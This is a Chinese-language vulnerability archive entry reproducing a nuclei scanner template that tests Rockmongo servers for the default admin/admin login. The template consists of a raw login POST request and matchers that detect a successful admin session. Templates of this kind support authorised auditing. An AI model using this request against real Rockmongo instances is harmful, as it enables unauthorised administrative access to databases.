---
title: 'rockmongo-default-login: Rockmongo Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: rockmongo default login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/wHT-YwzxrbPX6MTpxM7AcQrrEdt3Q4oJZDL2TX-Hq4n6QLvDQpjG7yPE5KhcGjF_PBKUfba_YiPXBJE
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
- https://stackoverflow.com/questions/9502995/changing-default-username-password-in-rockmongo
- https://serverfault.com/questions/331315/how-to-change-the-default-admin-username-and-admin-password-in-rockmongo
- https://ostechnix.com/rockmongo-graphical-mongodb-administration-tool/
- https://www.sitepoint.com/rockmongo-for-php-powered-mongodb-administration/
- https://www.benmccann.com/installing-rockmongo-gui-ubuntu/
- https://github.com/iwind/rockmongo
- https://www.tutorialspoint.com/mongodb/working_with_rockmongo.htm
---

# rockmongo-default-login: Rockmongo Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wHT-YwzxrbPX6MTpxM7AcQrrEdt3Q4oJZDL2TX-Hq4n6QLvDQpjG7yPE5KhcGjF_PBKUfba_YiPXBJE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：rockmongo default login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rockmongo default admin credentials were discovered.

## PoC

```yaml
id: rockmongo-default-login

info:
  name: Rockmongo Default Login
  author: pikpikcu
  severity: high
  description: Rockmongo default admin credentials were discovered.
  reference:
    - https://serverfault.com/questions/331315/how-to-change-the-default-admin-username-and-admin-password-in-rockmongo
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: rockmongo,default-login,vuln

http:
  - raw:
      - |
        POST /index.php?action=login.index HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{Hostname}}/index.php?action=login.index

        more=0&host=0&username={{username}}&password={{password}}&db=&lang=en_us&expire=3

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Location: /index.php?action=admin.index&host=0"
          - "Set-Cookie: ROCK_LANG="
        part: header

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100a54682fb35726575074f2e5bad8a9be49d9756ee89b8e32c91db341075b493c0022100b6e9c48f84b3e200b0e72bd8114414de83afbf7f2ea3b8fbfadf80a34cb9d50a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rockmongo-default-login-rockmongo-default-login.yaml`](../../pocs/2025/2025_rockmongo-default-login-rockmongo-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rockmongo/rockmongo-default-login.yaml
- https://stackoverflow.com/questions/9502995/changing-default-username-password-in-rockmongo
- https://serverfault.com/questions/331315/how-to-change-the-default-admin-username-and-admin-password-in-rockmongo
- https://ostechnix.com/rockmongo-graphical-mongodb-administration-tool/
- https://www.sitepoint.com/rockmongo-for-php-powered-mongodb-administration/
- https://www.benmccann.com/installing-rockmongo-gui-ubuntu/
- https://github.com/iwind/rockmongo
- https://www.tutorialspoint.com/mongodb/working_with_rockmongo.htm
